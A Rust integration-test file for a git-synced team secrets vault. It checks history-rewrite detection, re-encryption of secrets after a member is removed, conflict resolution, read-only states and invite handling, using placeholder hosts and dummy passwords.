        marco.edit("Db", |h| h.port = Some(3302));
        let _ = priya.sync();
        let o = marco.sync();
        assert!(!o.conflicts.is_empty(), "{o:?}");
        let m = marco.head();
        let st = marco.vault.store().unwrap();
        assert_eq!(st.parents(&m).unwrap().len(), 2);
        let view = TeamView::new(st, &marco.trust);
        let g = describe(st, &m, &view)
            .unwrap()
            .expect("a merge with an edit is said");
        assert_eq!(
            g.text,
            format!("{} merged (with edits)", name_of(&marco)),
            "{g:?}"
        );
        assert_eq!(g.items.len(), 1, "{g:?}");
        assert_eq!(g.items[0].path, "hosts/prod/db.toml");
        // A merge that kept its own side of a conflict: nothing differs from its first parent,
        // but it still wrote something its sides didn't merge to: said, with no items.
        let d = TempDir::new().unwrap();
        let root = d.path().join("c");
        let mut s = git_store(remote(&w, "priya", &rt).clone_into(&root).unwrap());
        let tip = s.get_ref(INCOMING).unwrap().unwrap();
        s.fast_forward(&tip).unwrap();
        let rel = "hosts/prod/web.toml";
        let web = std::fs::read_to_string(root.join(rel)).unwrap();
        let mut side = |host: &str| {
            s.reset_to(&tip).unwrap();
            std::fs::write(root.join(rel), web.replace("web.example.com", host)).unwrap();
            s.commit(&[PathBuf::from(rel)], "edit", None).unwrap()
        };
        let x = side("x.example.com");
        let _y = side("y.example.com");
        let kept = s
            .commit_merge(&x, &BTreeMap::new(), "Merge, keeping mine", None)
            .unwrap();
        assert!(s
            .changed_paths(s.parents(&kept).unwrap().first(), &kept)
            .unwrap()
            .is_empty());
        let view = TeamView::new(&s, &marco.trust);
        let g = describe(&s, &kept, &view)
            .unwrap()
            .expect("a merge that kept one side is still said");
        assert_eq!(g.text, "Someone merged (with edits)", "{g:?}");
        assert!(g.items.is_empty(), "{g:?}");
        // The side it dropped changed the host's address: counted.
        assert_eq!(g.security, 1, "{g:?}");
    }

    pub fn rewritten_remote_history_is_not_applied(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        let old = marco.head();
        priya.vault.put_host(&prod(), host("Later")).unwrap();
        let o = priya.sync();
        assert_eq!(o.pushed, 1, "{o:?}");
        let o = marco.sync();
        assert!(marco.has_host("Later"), "{o:?}");
        let trusted = marco.trust.clone();
        // The remote is force-pushed back to an older state.
        let mut s = GitStore::open(&priya.root).unwrap();
        let tip = priya.remote.fetch(&mut s).unwrap().unwrap();
        assert_eq!(
            priya.remote.push(&s, &old, Some(&tip)).unwrap(),
            PushOutcome::Pushed
        );
        marco.edit("Db", |h| h.port = Some(9));
        let head = marco.head();
        let o = marco.sync();
        assert_eq!(o.state, SyncState::HistoryRewritten, "{o:?}");
        assert!(o.applied.is_empty() && o.pushed == 0);
        assert_eq!(marco.head(), head);
        assert!(marco.has_host("Later"), "nothing rolled back");
        assert_eq!(marco.trust, trusted, "trust unchanged");
        assert_eq!(marco.remote_tip(), Some(old.clone()), "nothing pushed");
        // A remote that lost its main is rewritten, not a first push.
        if let Where::Bare(p) = &w {
            let r = git2::Repository::open_bare(p).unwrap();
            r.find_reference("refs/heads/main")
                .unwrap()
                .delete()
                .unwrap();
            let o = marco.sync();
            assert_eq!(o.state, SyncState::HistoryRewritten, "{o:?}");
            assert!(marco.remote.is_empty().unwrap(), "nothing pushed");
            r.reference(
                "refs/heads/main",
                git2::Oid::from_str(&old.0).unwrap(),
                false,
                "t",
            )
            .unwrap();
        }
        // An unrelated history is rewritten too.
        let d = TempDir::new().unwrap();
        let mut u = GitStore::init(d.path()).unwrap();
        let x = write_commit(&mut u, d.path(), "vault.toml", b"id = 'x'\n");
        assert_eq!(
            priya.remote.push(&u, &x, Some(&old)).unwrap(),
            PushOutcome::Pushed
        );
        let o = marco.sync();
        assert_eq!(o.state, SyncState::HistoryRewritten, "{o:?}");
        assert_eq!(marco.head(), head);
        // So is an emptied remote (here: one with no main any more is not reachable as such on
        // every transport, so the unrelated case stands for it). Restore for Gitea's next user.
        assert_eq!(
            priya.remote.push(&u, &x, Some(&x)).unwrap(),
            PushOutcome::Pushed
        );
    }

    /// M3-R11 admin recovery: "Push my version" force-pushes the admin's trusted head over a
    /// rewritten remote (with a lease on the tip it saw) and only then drops `pending_policy`.
    pub fn admin_push_my_version_repairs_a_rewritten_remote(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        let old = marco.head();
        priya.vault.put_host(&prod(), host("Later")).unwrap();
        assert_eq!(priya.sync().pushed, 1);
        // Her trusted head moves to the pushed change when it comes back from the remote.
        assert_eq!(priya.sync().state, SyncState::UpToDate);
        assert_eq!(marco.sync().state, SyncState::UpToDate);
        // Not rewritten: refused, trust untouched.
        let before = priya.trust.clone();
        assert!(matches!(
            push_my_version(&mut priya.vault, &priya.remote, &mut priya.trust),
            Err(CoreError::Conflict(_))
        ));
        assert_eq!(priya.trust, before);
        // The remote is force-pushed back to an older state.
        let mut s = GitStore::open(&priya.root).unwrap();
        let tip = priya.remote.fetch(&mut s).unwrap().unwrap();
        assert_eq!(
            priya.remote.push(&s, &old, Some(&tip)).unwrap(),
            PushOutcome::Pushed
        );
        assert_eq!(priya.sync().state, SyncState::HistoryRewritten);
        // A policy change seen but not joined: reset only by a successful push.
        priya.trust.pending_policy = vec![ChangeId("ef".repeat(20))];
        let head = priya.trust.trusted_head.clone().unwrap();
        assert_eq!(
            push_my_version(&mut priya.vault, &priya.remote, &mut priya.trust).unwrap(),
            PushOutcome::Pushed
        );
        assert!(priya.trust.pending_policy.is_empty());
        assert_eq!(priya.trust.trusted_head.as_ref(), Some(&head));
        assert_eq!(priya.remote_tip(), Some(head));
        assert_eq!(priya.sync().state, SyncState::UpToDate);
        let o = marco.sync();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        assert!(marco.has_host("Later"));
    }

    /// Local changes a removed device can never push are reset to the trusted head; the old
    /// local head stays under `refs/hopkeel/discarded/<stamp>`, never deleted.
    pub fn discard_refused_local_changes_keeps_a_recovery_ref(
        w: Where,
        rt: tokio::runtime::Handle,
    ) {
        let (mut priya, mut marco) = team(&w, &rt);
        let mut m = member_of(&marco.dev.ks, &priya.dev.ks);
        m.devices.clear();
        priya.vault.put_members(&m).unwrap();
        priya.vault.put_access(&[]).unwrap();
        assert_eq!(priya.sync().pushed, 2);
        marco.edit("Db", |h| h.port = Some(2002));
        let mine = marco.head();
        let o = marco.sync();
        assert!(
            matches!(o.state, SyncState::LocalChangesRefused { count: 1, .. }),
            "{o:?}"
        );
        let r = discard_local(&mut marco.vault, &marco.trust, 42).unwrap();
        assert_eq!(r.as_deref(), Some("refs/hopkeel/discarded/42"));
        let s = GitStore::open(&marco.root).unwrap();
        assert_eq!(s.get_ref("refs/hopkeel/discarded/42").unwrap(), Some(mine));
        assert_eq!(Some(marco.head()), marco.trust.trusted_head);
        assert_ne!(marco.host("Db").port, Some(2002), "the vault reloaded");
        // Nothing left to discard.
        assert_eq!(
            discard_local(&mut marco.vault, &marco.trust, 42).unwrap(),
            None
        );
        assert!(!matches!(
            marco.sync().state,
            SyncState::LocalChangesRefused { .. }
        ));
        // A second discard with the same stamp keeps the first one's ref.
        priya.vault.put_host(&prod(), host("One")).unwrap();
        let one = priya.head();
        let a = discard_local(&mut priya.vault, &priya.trust, 7)
            .unwrap()
            .unwrap();
        priya.vault.put_host(&prod(), host("Two")).unwrap();
        let two = priya.head();
        let b = discard_local(&mut priya.vault, &priya.trust, 7)
            .unwrap()
            .unwrap();
        assert_eq!(
            (a.as_str(), b.as_str()),
            ("refs/hopkeel/discarded/7", "refs/hopkeel/discarded/7-1")
        );
        let s = GitStore::open(&priya.root).unwrap();
        assert_eq!(s.get_ref(&a).unwrap(), Some(one));
        assert_eq!(s.get_ref(&b).unwrap(), Some(two));
        assert!(!priya.has_host("One") && !priya.has_host("Two"));
    }

    /// The secret's plaintext as `who` opens it at change `at` of `p`'s store.
    fn open_at(
        p: &Peer,
        at: &ChangeId,
        id: EntityId,
        who: &age::x25519::Identity,
    ) -> Option<String> {
        let blob = p
            .vault
            .store()
            .unwrap()
            .read_at(at, &format!("secrets/{id}.age"))
            .unwrap()?;
        let plain = hopkeel_core::crypto::secrets::open(&blob, who).ok()?;
        Some(String::from_utf8(secrecy::ExposeSecret::expose_secret(&plain).to_vec()).unwrap())
    }

    /// No change in `range(from, to)` holds a secret `who` can open.
    fn none_readable(p: &Peer, from: &ChangeId, to: &ChangeId, who: &age::x25519::Identity) {
        let st = p.vault.store().unwrap();
        let changes = st.range(Some(from), to).unwrap();
        for c in changes {
            for path in st.list_at(&c).unwrap() {
                let Some(id) = path
                    .strip_prefix("secrets/")
                    .and_then(|x| x.strip_suffix(".age"))
                else {
                    continue;
                };
                let blob = st.read_at(&c, &path).unwrap().unwrap();
                assert!(
                    hopkeel_core::crypto::secrets::open(&blob, who).is_err(),
                    "{id} readable at {c:?}"
                );
            }
        }
    }

    pub fn incoming_removal_reseals_queued_local_secrets_before_push(
        w: Where,
        rt: tokio::runtime::Handle,
    ) {
        let (mut priya, mut marco) = team(&w, &rt);
        // Ana views prod/: every prod secret is sealed to her too.
        let ana = dev("ana-laptop");
        priya
            .vault
            .put_members(&member_of(&ana.ks, &priya.dev.ks))
            .unwrap();
        priya
            .vault
            .put_access(&[
                Grant {
                    person: marco.dev.ks.person(),
                    area: "prod/".into(),
                    level: Level::Editor,
                },
                Grant {
                    person: ana.ks.person(),
                    area: "prod/".into(),
                    level: Level::Viewer,
                },
            ])
            .unwrap();
        assert_eq!(priya.sync().pushed, 2);
        assert_eq!(marco.sync().state, SyncState::UpToDate);

        // Marco, offline, queues two hosts with sealed proxy passwords: sealed to Ana as well.
        let to = [
            marco.dev.ks.device_recipient(),
            marco.dev.ks.recovery_recipient(),
        ];
        let mut secrets = vec![];
        for (label, pw) in [("Cache", "c-pw"), ("Queue", "q-pw")] {
            let s = marco
                .vault
                .batch(
                    |_| format!("add {label}"),
                    |v| {
                        let (s, _) = v.put_secret(SecretString::from(pw), &to)?;
                        let mut h = host(label);
                        h.proxy = Some(hopkeel_core::model::Proxy {
                            kind: hopkeel_core::model::ProxyKind::Socks5,
                            host: "proxy.example.com".into(),
                            port: 1080,
                            username: None,
                            password: Some(s),
                        });
                        v.put_host(&prod(), h)?;
                        Ok(s)
                    },
                )
                .unwrap();
            secrets.push((s, pw));
        }
        let queued = marco.head();
        for (s, pw) in &secrets {
            assert_eq!(
                open_at(&marco, &queued, *s, ana.ks.device_identity()).as_deref(),
                Some(*pw)
            );
        }

        // Priya removes Ana and pushes.
        priya.vault.remove_member(ana.ks.person()).unwrap();
        assert_eq!(priya.sync().pushed, 1);

        // Marco's round merges the removal and re-seals his queued secrets before the push: in
        // every change it pushes, not only the last.
        let trusted = marco.remote_tip().unwrap();
        let o = marco.send();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        assert_eq!(o.resealed.len(), 2, "{o:?}");
        let pushed = marco.remote_tip().unwrap();
        assert_eq!(pushed, marco.head());
        none_readable(&marco, &trusted, &pushed, ana.ks.device_identity());
        for (s, pw) in &secrets {
            assert_eq!(open_at(&marco, &pushed, *s, ana.ks.device_identity()), None);
            assert_eq!(
                open_at(&marco, &pushed, *s, marco.dev.ks.device_identity()).as_deref(),
                Some(*pw)
            );
            assert_eq!(
                open_at(&marco, &pushed, *s, priya.dev.ks.device_identity()).as_deref(),
                Some(*pw)
            );
        }
        // A second round has nothing left to re-seal and makes no change.
        let o = marco.sync();
        assert_eq!(
            (o.state, o.resealed.len(), o.pushed),
            (SyncState::UpToDate, 0, 0)
        );
        assert_eq!(marco.head(), pushed);
        // Priya verifies and applies all of it.
        let o = priya.sync();
        assert!(o.unverified.is_empty(), "{o:?}");
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        assert!(priya.has_host("Cache") && priya.has_host("Queue"));
    }

    /// The mirror: a teammate's new secret (sealed to Ana) arrives while this admin's removal of
    /// Ana is still queued. The merged secret is re-sealed before the removal goes out.
    pub fn local_removal_reseals_incoming_secrets_before_push(
        w: Where,
        rt: tokio::runtime::Handle,
    ) {
        let (mut priya, mut marco) = team(&w, &rt);
        let ana = dev("ana-laptop");
        priya
            .vault
            .put_members(&member_of(&ana.ks, &priya.dev.ks))
            .unwrap();
        priya
            .vault
            .put_access(&[
                Grant {
                    person: marco.dev.ks.person(),
                    area: "prod/".into(),
                    level: Level::Editor,
                },
                Grant {
                    person: ana.ks.person(),
                    area: "prod/".into(),
                    level: Level::Viewer,
                },
            ])
            .unwrap();
        assert_eq!(priya.sync().pushed, 2);
        assert_eq!(marco.sync().state, SyncState::UpToDate);
        let to = [
            marco.dev.ks.device_recipient(),
            marco.dev.ks.recovery_recipient(),
        ];
        let s = marco
            .vault
            .batch(
                |_| "add Cache".into(),
                |v| {
                    let (s, _) = v.put_secret(SecretString::from("c-pw"), &to)?;
                    let mut h = host("Cache");
                    h.proxy = Some(hopkeel_core::model::Proxy {
                        kind: hopkeel_core::model::ProxyKind::Socks5,
                        host: "proxy.example.com".into(),
                        port: 1080,
                        username: None,
                        password: Some(s),
                    });
                    v.put_host(&prod(), h)?;
                    Ok(s)
                },
            )
            .unwrap();
        assert_eq!(marco.send().pushed, 1);

        // Priya removes Ana before seeing Marco's change.
        priya.vault.remove_member(ana.ks.person()).unwrap();
        let trusted = priya.remote_tip().unwrap();
        let o = priya.sync();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        assert_eq!(o.resealed.len(), 1, "{o:?}");
        assert_eq!(o.resealed[0].kind, "proxy password");
        let pushed = priya.remote_tip().unwrap();
        assert_eq!(pushed, priya.head());
        none_readable(&priya, &trusted, &pushed, ana.ks.device_identity());
        assert_eq!(open_at(&priya, &pushed, s, ana.ks.device_identity()), None);
        assert_eq!(
            open_at(&priya, &pushed, s, marco.dev.ks.device_identity()).as_deref(),
            Some("c-pw")
        );
        let o = priya.sync();
        assert_eq!(
            (o.state, o.resealed.len(), o.pushed),
            (SyncState::UpToDate, 0, 0)
        );
        let o = marco.sync();
        assert!(o.unverified.is_empty(), "{o:?}");
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
    }

    /// Marco rewrites a secret (still sealed to Ana) while Priya removes Ana: the conflict keeps
    /// theirs, his queued version never goes out, and resolving "Mine" re-seals it.
    /// Marco's secret conflict after Priya removed Ana: (priya, marco, ana, secret, path, trusted).
    fn conflicted_secret(
        w: &Where,
        rt: &tokio::runtime::Handle,
    ) -> (Peer, Peer, Dev, EntityId, String, ChangeId) {
        let (mut priya, mut marco) = team(w, rt);
        let ana = dev("ana-laptop");
        priya
            .vault
            .put_members(&member_of(&ana.ks, &priya.dev.ks))
            .unwrap();
        let grants = [
            Grant {
                person: marco.dev.ks.person(),
                area: "prod/".into(),
                level: Level::Editor,
            },
            Grant {
                person: ana.ks.person(),
                area: "prod/".into(),
                level: Level::Viewer,
            },
        ];
        priya.vault.put_access(&grants).unwrap();
        let to = [priya.dev.ks.device_recipient()];
        let s = priya
            .vault
            .batch(
                |_| "add Cache".into(),
                |v| {
                    let (s, _) = v.put_secret(SecretString::from("p-pw"), &to)?;
                    let mut h = host("Cache");
                    h.proxy = Some(hopkeel_core::model::Proxy {
                        kind: hopkeel_core::model::ProxyKind::Socks5,
                        host: "proxy.example.com".into(),
                        port: 1080,
                        username: None,
                        password: Some(s),
                    });
                    v.put_host(&prod(), h)?;
                    Ok(s)
                },
            )
            .unwrap();
        assert_eq!(priya.send().pushed, 3);
        assert_eq!(marco.sync().state, SyncState::UpToDate);
        let path = format!("secrets/{s}.age");

        // Marco, offline, writes a new value sealed to everyone he knows of, Ana included.
        let keys = [
            priya.dev.ks.device_recipient(),
            marco.dev.ks.device_recipient(),
            ana.ks.device_recipient(),
        ];
        let blob = hopkeel_core::crypto::secrets::seal(
            &secrecy::SecretSlice::from(b"m-pw".to_vec()),
            &keys,
        )
        .unwrap();
        signed_change(&marco, &path, &blob, "secret: update");

        priya.vault.remove_member(ana.ks.person()).unwrap();
        assert_eq!(priya.sync().pushed, 1);

        let trusted = marco.remote_tip().unwrap();
        let o = marco.send();
        assert!(
            matches!(&o.state, SyncState::Conflicts { paths } if paths == std::slice::from_ref(&path)),
            "{o:?}"
        );
        // His only queued change was that version: it is kept aside as the conflict's "mine",
        // never pushed.
        assert_eq!(marco.remote_tip().unwrap(), marco.head());
        assert_eq!(marco.head(), trusted);

        (priya, marco, ana, s, path, trusted)
    }

    pub fn resolve_mine_after_removal_reseals(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco, ana, s, path, trusted) = conflicted_secret(&w, &rt);
        // Mine: his saved value, re-sealed for the current members in the resolving change.
        resolve(
            &mut marco.vault,
            &marco.conflicts,
            &path,
            &[(vec![], Choice::Mine)],
        )
        .unwrap();
        let head = marco.head();
        assert_eq!(open_at(&marco, &head, s, ana.ks.device_identity()), None);
        assert_eq!(
            open_at(&marco, &head, s, marco.dev.ks.device_identity()).as_deref(),
            Some("m-pw")
        );
        let o = marco.send();
        assert_eq!(
            (o.state.clone(), o.pushed),
            (SyncState::UpToDate, 1),
            "{o:?}"
        );
        assert_eq!(marco.store_range_len(&trusted), 1);
        none_readable(&marco, &trusted, &marco.head(), ana.ks.device_identity());
        let o = priya.sync();
        assert!(o.unverified.is_empty(), "{o:?}");
        assert_eq!(
            open_at(&priya, &priya.head(), s, priya.dev.ks.device_identity()).as_deref(),
            Some("m-pw")
        );
    }

    /// "Theirs" keeps the trusted version as is: no change, nothing to re-seal.
    pub fn resolve_theirs_after_removal_makes_no_change(w: Where, rt: tokio::runtime::Handle) {
        let (_priya, mut marco, _ana, _s, path, trusted) = conflicted_secret(&w, &rt);
        resolve(
            &mut marco.vault,
            &marco.conflicts,
            &path,
            &[(vec![], Choice::Theirs)],
        )
        .unwrap();
        assert_eq!(marco.head(), trusted);
        let o = marco.sync();
        assert_eq!(
            (o.state.clone(), o.pushed),
            (SyncState::UpToDate, 0),
            "{o:?}"
        );
    }

    pub fn member_added_then_removed_round_trip(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        marco.edit("Db", |h| h.port = Some(2001));
        let o = marco.sync();
        assert_eq!(o.pushed, 1, "{o:?}");
        let o = priya.sync();
        assert!(o.unverified.is_empty(), "{o:?}");
        assert_eq!(priya.host("Db").port, Some(2001));

        // Priya removes Marco's device and grant.
        let mut m = member_of(&marco.dev.ks, &priya.dev.ks);
        m.devices.clear();
        priya.vault.put_members(&m).unwrap();
        priya.vault.put_access(&[]).unwrap();
        let o = priya.sync();
        assert_eq!(o.pushed, 2, "{o:?}");
        // Marco, not yet synced, edits on the old base. His sync sees the removal at the trusted
        // head: the vault turns read-only, his change stays local, nothing is merged or pushed.
        let tip = marco.remote_tip();
        marco.edit("Db", |h| h.port = Some(2002));
        let o = marco.sync();
        assert!(o.unverified.is_empty(), "{o:?}");
        assert!(
            matches!(&o.state, SyncState::LocalChangesRefused { count: 1, reason }
                if reason.contains("no longer a member")),
            "{o:?}"
        );
        assert_eq!((o.pushed, marco.remote_tip()), (0, tip.clone()));
        assert_eq!(
            marco.host("Db").port,
            Some(2002),
            "his edit is kept locally"
        );
        assert!(
            marco.vault.read_only(),
            "membership follows the trusted head"
        );
        assert!(matches!(
            marco.vault.put_host(&prod(), host("More")),
            Err(CoreError::ReadOnlyVault)
        ));
        // Priya is not held up by any of it.
        let o = priya.sync();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        assert_eq!(priya.host("Db").port, Some(2001));
        // Later rounds keep refusing; new team changes are not merged into a removed device.
        priya.vault.put_host(&prod(), host("After")).unwrap();
        assert_eq!(priya.sync().pushed, 1);
        let o = marco.sync();
        assert!(
            matches!(o.state, SyncState::LocalChangesRefused { .. }),
            "{o:?}"
        );
        assert_eq!(o.pushed, 0);
        assert!(!marco.has_host("After"));
        // Re-added: Marco becomes writable again, merges the team's changes, and his locally
        // refused edit now verifies and is pushed.
        priya
            .vault
            .put_members(&member_of(&marco.dev.ks, &priya.dev.ks))
            .unwrap();
        priya
            .vault
            .put_access(&[Grant {
                person: marco.dev.ks.person(),
                area: "prod/".into(),
                level: Level::Editor,
            }])
            .unwrap();
        assert_eq!(priya.sync().pushed, 2);
        let o = marco.sync();
        assert_eq!(
            (o.state.clone(), o.pushed),
            (SyncState::UpToDate, 2),
            "{o:?}"
        );
        assert!(!marco.vault.read_only());
        assert!(marco.has_host("After"));
        // Priya's trusted head was still before the re-add: Marco's stale edit gets one round of
        // review (verdicts are judged against each device's own trusted head), then verifies.
        let o = priya.sync();
        assert!(
            matches!(o.state, SyncState::WaitingForReview { .. }),
            "{o:?}"
        );
        assert!(o
            .unverified
            .iter()
            .any(|(_, r)| matches!(r, Reason::AccessChangedSince { .. })));
        assert_eq!(priya.host("Db").port, Some(2001));
        let o = priya.sync();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        assert!(o.unverified.is_empty(), "{o:?}");
        assert_eq!(priya.host("Db").port, Some(2002));
    }

    /// A newer-format vault.toml that arrives by sync makes the vault read-only: an older build
    /// never writes into it or pushes.
    pub fn newer_format_by_sync_turns_read_only(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        let rel = hopkeel_core::policy::META_FILE;
        let meta = std::fs::read_to_string(priya.root.join(rel)).unwrap();
        let newer: String = meta
            .lines()
            .map(|l| {
                if l.starts_with("format_version") {
                    "format_version = \"99.0\"".to_string()
                } else {
                    l.to_string()
                }
            })
            .collect::<Vec<_>>()
            .join("\n")
            + "\n";
        signed_change(&priya, rel, newer.as_bytes(), "vault: format 99");
        let o = priya.sync();
        assert_eq!(o.pushed, 1, "{o:?}");
        let tip = marco.remote_tip();
        let o = marco.sync();
        assert_eq!(
            (o.state.clone(), o.applied.len()),
            (SyncState::UpToDate, 1),
            "{o:?}"
        );
        assert!(marco.vault.read_only() && marco.vault.newer_format());
        assert!(matches!(
            marco.vault.put_host(&prod(), host("OldBuildWrite")),
            Err(CoreError::ReadOnlyVault)
        ));
        let o = marco.sync();
        assert_eq!(o.pushed, 0, "{o:?}");
        assert_eq!(marco.remote_tip(), tip);
    }

    /// M3-R20: Priya invites Ana (viewer on prod/); Ana clones with her own git credentials,
    /// pins the invite's admin fingerprint, and pushes a join request; Priya's next sync matches
    /// it, approves (member + grant + re-encryption in one change) and deletes the request; Ana's
    /// next sync makes her a member who can open the prod secret. A wrong-code request is ignored.
    pub fn invite_round_trip(w: Where, rt: tokio::runtime::Handle) {
        use hopkeel_core::invite::*;
        use hopkeel_core::keybundle::KeyBundle;
        let mut priya = create(&w, &rt);
        let mut scratch = GitStore::open(&priya.root).unwrap();
        // Gitea keeps refs across runs: start with no join requests.
        for (n, _) in priya.remote.fetch_refs(&mut scratch, JOIN_PREFIX).unwrap() {
            priya.remote.delete_ref(&n).unwrap();
        }
        let to = [priya.dev.ks.device_recipient()];
        let secret = priya
            .vault
            .batch(
                |_| "add api".into(),
                |v| {
                    let (s, _) = v.put_secret(SecretString::from("api-pw"), &to)?;
                    let mut h = host("Api");
                    h.proxy = Some(hopkeel_core::model::Proxy {
                        kind: hopkeel_core::model::ProxyKind::Socks5,
                        host: "proxy.example.com".into(),
                        port: 1080,
                        username: None,
                        password: Some(s),
                    });
                    v.put_host(&prod(), h)?;
                    Ok(s)
                },
            )
            .unwrap();
        assert_eq!(priya.send().state, SyncState::UpToDate);

        // Priya's invite: the code is kept only as K(code); the text names the anchor's signer.
        let code = InviteCode::generate();
        let head = priya.trust.trusted_head.clone().unwrap();
        let fu =
            hopkeel_core::verify::first_use(priya.vault.store().unwrap(), &head, None).unwrap();
        let admin_fp = fu.anchor_signer.unwrap();
        let now = 1_900_000_000;
        let grants = vec![InviteGrant {
            area: "prod/".into(),
            level: Level::Viewer,
        }];
        let mut invites = vec![Invite::new(priya.vault.id(), &code, grants, now).unwrap()];
        let url = match &w {
            Where::Bare(p) => p.display().to_string(),
            Where::Gitea => GITEA.to_string(),
        };
        let text = invite_text(&url, None, &admin_fp, &code);

        // Ana joins with Marco's git credentials (the admin granted git access).
        let ana = dev("ana-laptop");
        let dir = TempDir::new().unwrap();
        let root = dir.path().join("vault");
        let r = remote(&w, "marco", &rt);
        let mut c = clone_remote(&r, &root, Some(&ana.ks.public_key())).unwrap();
        let other = "SHA256:BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB";
        assert_eq!(
            pin_trust(c.vault, &c.first_use, other).unwrap_err().kind(),
            "Forbidden"
        );
        // (The bare remote's URL is a local path, which an invite text refuses: parse it only
        // over Gitea.)
        let pinned = match &w {
            Where::Gitea => parse_invite_text(text.expose_secret()).unwrap().admin_fp,
            Where::Bare(_) => admin_fp.clone(),
        };
        let mut trust = pin_trust(c.vault, &c.first_use, &pinned).unwrap();
        let o = checkout_trusted(&mut *c.store, &mut trust).unwrap();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        let mine = KeyBundle::from_member(&member_of(&ana.ks, &ana.ks)).unwrap();
        let (name, bytes) = join_request(&mine, &code, now + 60).unwrap();
        r.push_ref(&*c.store, &name, &bytes).unwrap();
        let eve = dev("eve-laptop");
        let forged = KeyBundle::from_member(&member_of(&eve.ks, &eve.ks)).unwrap();
        let (fname, fbytes) = join_request(&forged, &InviteCode::generate(), now + 60).unwrap();
        r.push_ref(&*c.store, &fname, &fbytes).unwrap();
        drop(c);
        let (vault, err) =
            Vault::open_clone(&root, Some(ana.ks.clone()), trust.trusted_head.as_ref()).unwrap();
        assert!(matches!(err, Some(CoreError::NotAMember)), "{err:?}");
        let mut ana = Peer {
            dev: ana,
            conflicts: dir.path().join("conflicts"),
            _dir: dir,
            root,
            vault,
            trust,
            remote: r,
        };

        // Priya's next sync: one request matches her invite; the forged one is ignored.
        let refs = priya.remote.fetch_refs(&mut scratch, JOIN_PREFIX).unwrap();
        assert_eq!(refs.len(), 2);
        let mut matched = None;
        for (n, b) in &refs {
            match match_request(n, b.as_deref().unwrap(), &invites, now + 120) {
                Match::Invite(0, req) => matched = Some(req),
                Match::Ignore => assert_eq!(n, &fname),
                m => panic!("{m:?}"),
            }
        }
        let req = matched.unwrap();
        assert_eq!(req.bundle, mine);
        let rules: Vec<_> = invites[0]
            .grants
            .iter()
            .map(|g| (g.area.clone(), g.level))
            .collect();
        let before = priya.head();
        priya
            .vault
            .add_person(&req.bundle, Role::Member, &rules, &|_, _| {})
            .unwrap();
        assert_eq!(
            priya.vault.store().unwrap().parents(&priya.head()).unwrap(),
            vec![before],
            "one change"
        );
        invites[0].used = true;
        let o = priya.sync();
        assert_eq!(
            (o.state.clone(), o.pushed),
            (SyncState::UpToDate, 1),
            "{o:?}"
        );
        priya.remote.delete_ref(&req.name).unwrap();
        // Single use: the same request again is refused (deleted).
        assert_eq!(
            match_request(&name, &bytes, &invites, now + 180),
            Match::Delete
        );
        let left = priya.remote.fetch_refs(&mut scratch, JOIN_PREFIX).unwrap();
        assert_eq!(
            left.iter().map(|(n, _)| n.clone()).collect::<Vec<_>>(),
            vec![fname.clone()]
        );
        priya.remote.delete_ref(&fname).unwrap();

        // Ana's next sync: she is a member, writable, and can open the prod secret.
        let o = ana.sync();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        assert!(!ana.vault.read_only());
        let pw = ana.vault.get_secret(secret, &ana.dev.ks).unwrap();
        assert_eq!(pw.expose_secret(), "api-pw");
    }

    pub fn clone_by_non_member_is_read_only(w: Where, rt: tokio::runtime::Handle) {
        let _priya = create(&w, &rt);
        let (mut ana, err) = join(&w, "marco", dev("ana-laptop"), &rt);
        assert!(matches!(err, Some(CoreError::NotAMember)), "{err:?}");
        assert!(ana.vault.read_only());
        assert!(ana.has_host("Db"));
        assert!(matches!(
            ana.vault.put_host(&prod(), host("Mine")),
            Err(CoreError::ReadOnlyVault)
        ));
        // A read-only clone still syncs down and pushes nothing.
        let o = ana.sync();
        assert_eq!((o.state, o.pushed), (SyncState::UpToDate, 0));
    }

    // -----------------------------------------------------------------------------------------
    // Owner redesign R2: one vault in view, the safety steps.

    fn to_me(p: &Peer) -> [age::x25519::Recipient; 2] {
        [p.dev.ks.device_recipient(), p.dev.ks.recovery_recipient()]
    }

    fn rows(p: &Peer) -> Vec<ChangeId> {
        outbox::waiting(&p.vault, &*p.dev.ks, p.trust.trusted_head.as_ref()).unwrap()
    }

    /// A change that adds or changes a secret in a team vault waits on this device: a round
    /// pushes what came before it and nothing from it on, until it is sent. Ask before sending
    /// holds every change.
    pub fn secret_changes_wait_until_sent_background_sync_skips_them(
        w: Where,
        rt: tokio::runtime::Handle,
    ) {
        let (_priya, mut marco) = team(&w, &rt);
        // A plain edit goes out as before.
        marco.edit("Db", |h| h.port = Some(2201));
        let o = marco.sync();
        assert_eq!(
            (o.state.clone(), o.pushed),
            (SyncState::UpToDate, 1),
            "{o:?}"
        );
        assert!(rows(&marco).is_empty());
        let sent = marco.remote_tip().unwrap();

        // A new secret waits, and so does the edit made after it.
        marco
            .vault
            .put_secret(SecretString::from("pw-1"), &to_me(&marco))
            .unwrap();
        let secret = marco.head();
        marco.edit("Web", |h| h.port = Some(2202));
        let after = marco.head();
        for _ in 0..2 {
            let o = marco.sync();
            assert_eq!(
                (o.state.clone(), o.pushed),
                (SyncState::UpToDate, 0),
                "{o:?}"
            );
        }
        assert_eq!(marco.remote_tip(), Some(sent), "nothing left the device");
        assert_eq!(rows(&marco), vec![secret.clone(), after.clone()]);

        // Sending the secret's row releases it (and what waits only behind it).
        outbox::release(
            &mut marco.vault,
            &*marco.dev.ks,
            marco.trust.trusted_head.as_ref(),
            &secret,
        )
        .unwrap();
        let o = marco.sync();
        assert_eq!(
            (o.state.clone(), o.pushed),
            (SyncState::UpToDate, 2),
            "{o:?}"
        );
